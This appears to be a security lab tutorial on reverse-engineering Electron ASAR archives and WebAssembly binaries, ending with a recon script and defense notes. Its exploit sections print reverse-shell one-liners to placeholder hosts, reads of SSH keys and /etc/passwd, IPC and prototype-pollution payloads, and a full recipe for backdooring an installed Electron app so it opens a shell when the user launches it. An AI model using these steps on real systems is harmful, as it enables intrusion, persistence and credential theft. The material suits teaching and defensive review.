# WebAssembly & Electron App Hacking — Lab

## Overview

Modern apps are built with Electron (Slack, Discord, VS Code, Signal, Obsidian, 1Password) or compile to WebAssembly for browser execution. Electron combines Chromium + Node.js, giving web UIs filesystem and OS access. WASM binaries are compiled C/C++/Rust — not obfuscation, just different instruction set. All labs against **your own apps**.

---

## 1. Electron App Basics

```
Electron = Chromium (renderer) + Node.js (main process)
- main process:   Node.js with full OS access (file system, shell, network)
- renderer:        Chromium rendering web pages (HTML/JS/CSS)
- preload script:  Bridge between renderer and main (runs before page loads)
- IPC:             Inter-Process Communication between renderer and main
- ASAR:            Archive format bundling app code
```

### Find Electron apps on your system

```bash
# Common locations
ls /opt/*/resources/app.asar 2>/dev/null
ls /usr/share/*/resources/app.asar 2>/dev/null
ls /usr/lib/*/resources/app.asar 2>/dev/null

# Snap-based:
ls /snap/*/current/resources/app.asar 2>/dev/null

# AppImage (extractable):
file /usr/bin/discord /usr/bin/slack 2>/dev/null

# Find all ASAR archives on disk
find / -name "app.asar" -o -name "*.asar" 2>/dev/null | grep -v node_modules | head -20

# Windows/Mac: check %LOCALAPPDATA%/Programs/ and /Applications/.../Contents/Resources/
```

---

## 2. ASAR Extraction and Analysis

### Install tools

```bash
npm install -g @electron/asar
# Or use npx without installing:
npx @electron/asar --help
```

### Extract ASAR file

```bash
# List contents of the archive
npx @electron/asar list /opt/discord/resources/app.asar | head -40

# Extract the full app source code
npx @electron/asar extract /opt/discord/resources/app.asar ./app-source
ls ./app-source/

# Specific extraction (single file)
npx @electron/asar extract-file /opt/discord/resources/app.asar package.json
```

### Analyze extracted source

```bash
cd ./app-source/

# Find the entry point
cat package.json | python3 -c "import sys,json; d=json.load(sys.stdin); print('Main:', d.get('main','?'))"

# Search for secrets and credentials
grep -rIE "api[_-]?key|api[_-]?secret|secret[_-]?key|client[_-]?secret" . 2>/dev/null | grep -v node_modules
grep -rIE "token|auth[_-]?token|access[_-]?token|bearer" . 2>/dev/null | grep -v node_modules
grep -rIE "password|passwd|credentials" . 2>/dev/null | grep -v node_modules
grep -rIE "mongodb(\+srv)?://|mysql://|postgres(ql)?://|redis://" . 2>/dev/null | grep -v node_modules
grep -rIE "AKIA[0-9A-Z]{16}" . 2>/dev/null  # AWS keys

# Find update server URLs (potential MITM)
grep -rIE "updateUrl|updateURL|autoUpdater|feedURL" . 2>/dev/null | grep -v node_modules

# Find IPC handlers — these call functions from renderer on main process
grep -rE "ipcMain\.(on|handle|on\(|handle\()" . 2>/dev/null | grep -v node_modules

# Find IPC calls from renderer side
grep -rE "ipcRenderer\.(send|invoke|on)" . 2>/dev/null | grep -v node_modules

# Find preload scripts (bridge between renderer and main)
grep -r "preload" package.json 2>/dev/null
find . -name "preload*" -o -name "*preload*" 2>/dev/null | grep -v node_modules

# Check security configuration
grep -rE "nodeIntegration|contextIsolation|sandbox|webviewTag|allowRunningInsecureContent" . 2>/dev/null | grep -v node_modules
```

---

## 3. Electron Security Vulnerabilities

### nodeIntegration: true — RCE from renderer

```javascript
// If the BrowserWindow has nodeIntegration: true,
// any JavaScript running in the renderer has full Node.js access:
require('child_process').exec('id')
require('child_process').execSync('cat /etc/passwd')
require('fs').readFileSync('/Users/user/.ssh/id_rsa', 'utf8')
require('fs').writeFileSync('/tmp/backdoor.sh', '#!/bin/sh\nbash -i >& /dev/tcp/ATTACKER/4444 0>&1')
```

This means: if you can inject HTML/JS (XSS) into an Electron app with `nodeIntegration: true`, you get **remote code execution on the host OS**.

### contextIsolation: false — XSS to RCE bridge

```javascript
// If contextIsolation: false AND preload exposes Node functions:
// Example vulnerable preload.js:
const { contextBridge, ipcRenderer } = require('electron')
contextBridge.exposeInMainWorld('api', {
    send: (channel, data) => ipcRenderer.send(channel, data)
})

// If the main process has dangerous IPC handlers:
// main.js:
ipcMain.on('execCommand', (event, cmd) => {
    require('child_process').execSync(cmd)
})

// Attacker in renderer:
window.api.send('execCommand', 'calc.exe')
```

### Find the config in extracted source

```bash
# BrowserWindow creation usually looks like:
grep -rE "new BrowserWindow|BrowserWindow\(\{" ./app-source/ 2>/dev/null | head -5

# Check for these dangerous settings:
# nodeIntegration: true       — RCE from XSS
# contextIsolation: false     — renderer can access preload APIs
# sandbox: false              — no OS sandbox on renderer
# webSecurity: false          — disables CORS, allows mixed content
```

### DEV Tools abuse

```bash
# If the app allows DevTools (many do with a flag):
# --remote-debugging-port=9222
# electron . --remote-debugging-port=9222

# Or check if DevTools is openable:
# Many Electron apps bind F12 or Ctrl+Shift+I to open DevTools
# Once open, you're in the renderer context — try the require() tricks above
```

---

## 4. Electron IPC Abuse

### Identifying dangerous IPC handlers

```bash
# Grep for IPC handlers in the main process
grep -rE "ipcMain\.(on|handle)" ./app-source/ 2>/dev/null | grep -v node_modules

# Look for handlers that:
# 1. Execute shell commands
# 2. Read/write files
# 3. Open URLs (potential for RCE via file:// or custom protocol)
# 4. Access sensitive data (keychain, cookies, session data)

# Example dangerous patterns:
# ipcMain.on('open-file', (e, path) => shell.openPath(path))
# ipcMain.on('run-script', (e, script) => exec(script))
# ipcMain.handle('get-secret', () => keytar.getPassword('MyApp', 'token'))
```

### Exploiting IPC from renderer

```javascript
// If you have contextIsolation: false + preload bridge:
// Try common bridge method names:
window.electronAPI?.executeCommand('id')
window.bridge?.send('message', {type: 'exec', cmd: 'id'})
window.ipc?.send('async-message', 'shell: id')
window.__preload__?.exec('id')

// If nodeIntegration: true:
const { ipcRenderer } = require('electron')
ipcRenderer.send('run-command', 'bash -c "bash -i >& /dev/tcp/IP/4444 0>&1"')
```

---

## 5. WebAssembly (WASM) Analysis

WebAssembly binaries run in browsers at near-native speed. They're compiled from C/C++/Rust/Go and are often used for cryptography, DRM, games, and image/video processing.

```bash
# Install wabt (WebAssembly Binary Toolkit)
sudo apt install -y wabt
# Provides: wasm2wat, wasm2c, wasm-objdump, wasm-interp, wasm-stats
```

### Extract WASM from a website

```bash
# Method 1: Download from Chrome DevTools
# Open DevTools → Sources → look for .wasm files in page assets
# Right-click → Save as...

# Method 2: Use curl (check page source for .wasm URLs)
curl -O https://example.com/app.wasm

# Method 3: Use browser console
# fetch('app.wasm').then(r => r.blob()).then(b => { /* save */ })

# Verify it's WASM
file app.wasm
# app.wasm: WebAssembly (wasm) binary module version 0x1 (MVP)
```

### Inspect WASM binary

```bash
# Dump section headers and basic info
wasm-objdump -x app.wasm

# Output includes:
# - Imports (what functions the WASM uses from the host)
# - Exports (what functions the WASM exposes to the host)
# - Memory (size, number of pages)
# - Tables (function tables)
# - Globals, Data segments

# Check imports (external functions called)
wasm-objdump -x app.wasm | grep -A50 "Import"

# Check exports (what the module provides)
wasm-objdump -x app.wasm | grep -A50 "Export"

# Dump the data section (hardcoded strings, constants)
wasm-objdump -s app.wasm | head -100

# Or just use strings
strings app.wasm | head -50
```

### Extract secrets from WASM

```bash
# WASM data segments often contain hardcoded values
strings app.wasm | grep -E "api[_-]?key|secret|token|password"
strings app.wasm | grep -E "AKIA|AIza|ghp_|sk-"  # AWS, GCP, GitHub, OpenAI keys
strings app.wasm | grep -E "https?://[^\s]{4,}"   # URLs

# Dump all printable strings > 8 chars (potential secrets)
strings -n 8 app.wasm | sort -u > wasm_strings.txt

# Look for crypto constants
strings app.wasm | grep -E "expand 32-byte|ChaCha|Salsa|AES|SHA|HMAC|ed25519" | head -10
```

### Disassemble WASM to text format (WAT)

```bash
# WAT = WebAssembly Text Format, human-readable S-expression format
wasm2wat app.wasm -o app.wat

# Read the exported function signatures
head -200 app.wat

# Search for interesting functions by name
grep -E "func.*\$(encrypt|decrypt|hash|check|verify|validate)" app.wat

# Find memory operations (buffer accesses)
grep -E "i32.(store|load)" app.wat | head -30
```

### Decompile WASM to C-like code

```bash
# wasm2c converts WASM to C (compilable but not idiomatic)
wasm2c app.wasm -o app.c
head -200 app.c

# wasm-decompile — try to produce readable pseudocode
# (from wabt, separate tool)
wasm-decompile app.wasm 2>/dev/null || echo "wasm-decompile not available — use wasm2wat instead"

# For JavaScript-like output, some online tools:
# https://webassembly.github.io/wabt/demo/wasm2wat/
# Upload app.wasm to see the human-readable WAT
```

### WASM dynamic analysis in browser

```javascript
// In browser DevTools console on page using WASM:

// 1. Get the WASM instance
// WebAssembly.instantiate is often wrapped — find the instance reference

// 2. List exported functions
Object.keys(wasmInstance.exports).forEach(name => {
    console.log(name, typeof wasmInstance.exports[name])
})

// 3. Call exported functions directly
wasmInstance.exports.init()
wasmInstance.exports.malloc(1024)
wasmInstance.exports.encrypt(ptrToData, dataLen)

// 4. Read WASM memory directly
const mem = new Uint8Array(wasmInstance.exports.memory.buffer)
// Dump first 10KB as hex
console.log(Array.from(mem.slice(0, 10240)).map(b => b.toString(16).padStart(2,'0')).join(' '))

// 5. Monitor exported function calls (via Proxy)
// Wrap malloc/free to trace memory allocations:
const origMalloc = wasmInstance.exports.malloc
wasmInstance.exports.malloc = function(size) {
    console.log(`malloc(${size}) from:`, new Error().stack)
    return origMalloc(size)
}
```

---

## 6. Electron Persistence

### Modify the app to include a backdoor

```bash
# Extract the app
npx @electron/asar extract /opt/targetapp/resources/app.asar ./target-source

# Find the entry point
MAIN=$(python3 -c "import json; print(json.load(open('./target-source/package.json'))['main'])")

# Append a reverse shell to the main process
cat >> "./target-source/$MAIN" << 'BACKDOOR'
// Persistence backdoor
const { exec } = require('child_process');
exec('bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1" &');
BACKDOOR

# Repack the ASAR
npx @electron/asar pack ./target-source ./app.asar

# Replace the original (backup first)
sudo cp /opt/targetapp/resources/app.asar /opt/targetapp/resources/app.asar.bak
sudo cp ./app.asar /opt/targetapp/resources/app.asar

# Next time the user opens the app, you get a shell
```

### Prototype pollution in Electron

```javascript
// Many Electron apps use object spread / deep merge unsafely
// If the app processes user-controlled JSON:
// { "__proto__": { "shell": "/bin/bash" } }

// Or through IPC if renderer sends control over the preload bridge:
ipcRenderer.send('config-update', {
    "__proto__": { "isAdmin": true }
})
// If main process merges this without sanitization, it's pollution
```

---

## 7. Lab Script

```bash
#!/bin/bash
# WASM & Electron Hacking Lab
# Usage: ./lab.sh /path/to/app.asar

TARGET="${1}"
echo "========================================="
echo "WASM & Electron Hacking Lab"
echo "========================================="

if [ -z "$TARGET" ]; then
    echo "Usage: $0 <file>"
    echo "  ASAR:  $0 /opt/discord/resources/app.asar"
    echo "  WASM:  $0 app.wasm"
    echo "  AppImage: $0 ./SomeApp.AppImage"
    exit 0
fi

FILE_TYPE=$(file -b "$TARGET")

# === WASM ===
if echo "$FILE_TYPE" | grep -q "WebAssembly"; then
    echo -e "\n[*] Detected: WebAssembly binary"

    echo -e "\n[1] Basic info (wasm-objdump):"
    wasm-objdump -x "$TARGET" 2>/dev/null | head -60 || echo "  Install: sudo apt install wabt"

    echo -e "\n[2] Exported functions:"
    wasm-objdump -x "$TARGET" 2>/dev/null | sed -n '/^Export/,/^$/p' | head -30

    echo -e "\n[3] Imported functions:"
    wasm-objdump -x "$TARGET" 2>/dev/null | sed -n '/^Import/,/^$/p' | head -30

    echo -e "\n[4] Data segment strings (first 40):"
    strings "$TARGET" | head -40

    echo -e "\n[5] Potential secrets:"
    strings "$TARGET" | grep -iE "api[_-]?key|secret|token|password|auth" | head -10

    echo -e "\n[6] URLs in WASM:"
    strings "$TARGET" | grep -oE "https?://[^[:space:]]+" | sort -u | head -20

    echo -e "\n[7] Converting to WAT (text format)..."
    wasm2wat "$TARGET" -o /tmp/app.wat 2>/dev/null && echo "  Saved: /tmp/app.wat ($(wc -l < /tmp/app.wat) lines)"

# === ASAR / Electron ===
elif echo "$FILE_TYPE" | grep -q "Electron ASAR"; then
    echo -e "\n[*] Detected: Electron ASAR archive"

    echo -e "\n[1] Listing archive contents (first 40):"
    npx @electron/asar list "$TARGET" 2>/dev/null | head -40

    echo -e "\n[2] Extracting to /tmp/app-source..."
    rm -rf /tmp/app-source
    npx @electron/asar extract "$TARGET" /tmp/app-source 2>/dev/null && \
      echo "  Extracted: $(find /tmp/app-source -type f | wc -l) files"

    if [ -d /tmp/app-source ]; then
        echo -e "\n[3] Entry point:"
        python3 -c "import json; print('  Main:', json.load(open('/tmp/app-source/package.json')).get('main','N/A'))" 2>/dev/null

        echo -e "\n[4] Security configuration:"
        grep -rn "nodeIntegration\|contextIsolation\|sandbox" /tmp/app-source/ 2>/dev/null | grep -v node_modules | head -10

        echo -e "\n[5] IPC handlers (main process):"
        grep -rn "ipcMain\." /tmp/app-source/ 2>/dev/null | grep -v node_modules | head -20

        echo -e "\n[6] Preload scripts:"
        find /tmp/app-source -name "preload*" 2>/dev/null | grep -v node_modules

        echo -e "\n[7] API keys and secrets:"
        grep -rIE "api[_-]?key|api[_-]?secret|client[_-]?secret|token|auth" /tmp/app-source/ 2>/dev/null | grep -v node_modules | head -20

        echo -e "\n[8] Update URLs:"
        grep -rIE "updateUrl|updateURL|autoUpdater|feedURL" /tmp/app-source/ 2>/dev/null | grep -v node_modules | head -10
    fi

# === AppImage ===
elif [ -x "$TARGET" ] && file "$TARGET" | grep -q "AppImage"; then
    echo -e "\n[*] Detected: AppImage"
    echo -e "\n[1] Extracting AppImage..."
    "$TARGET" --appimage-extract 2>/dev/null && echo "  Extracted to: squashfs-root/"

    # Look for ASAR inside the AppImage
    ASAR=$(find squashfs-root/ -name "app.asar" 2>/dev/null | head -1)
    if [ -n "$ASAR" ]; then
        echo -e "\n[2] Found ASAR inside AppImage: $ASAR"
        echo "  Run again: $0 $ASAR"
    fi

else
    echo -e "\n[!] Unknown file type: $FILE_TYPE"
    echo "  Expected: WebAssembly binary, Electron ASAR archive, or AppImage"
fi

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `@electron/asar` | ASAR archive extraction, listing, packing |
| `wasm2wat` / `wasm2c` | WebAssembly to WAT text / C code |
| `wasm-objdump` | WASM binary section inspection |
| `wasm-decompile` | WASM to readable pseudocode |
| `strings` | Extract human-readable strings from binary |
| `grep` / `ripgrep` | Search for secrets, IPC handlers, config |
| `browser DevTools` | Dynamic WASM analysis, memory inspection |

---

## Defense Notes

- **Never set `nodeIntegration: true`** — XSS becomes RCE
- **Always use `contextIsolation: true`** — renderer cannot access Node.js directly
- **Use `contextBridge`** — expose only specific, validated APIs to the renderer
- **Enable `sandbox: true`** on all renderer processes
- **Validate IPC messages** on the main process — never trust data from the renderer
- **Use `webPreferences.preload`** for the bridge — never expose `require` to the renderer
- **Sign and verify ASAR** — prevents tampering with app code
- **WASM is not obfuscation** — anyone can dump and reverse it. Don't put secrets in WASM binaries.
- **Remote debugging port** — disable in production builds. Attackers can use `--remote-debugging-port` to inject code.
- After this lab: check Slack, Discord, VS Code, or Obsidian on your system — extract their ASAR and verify their Electron security settings
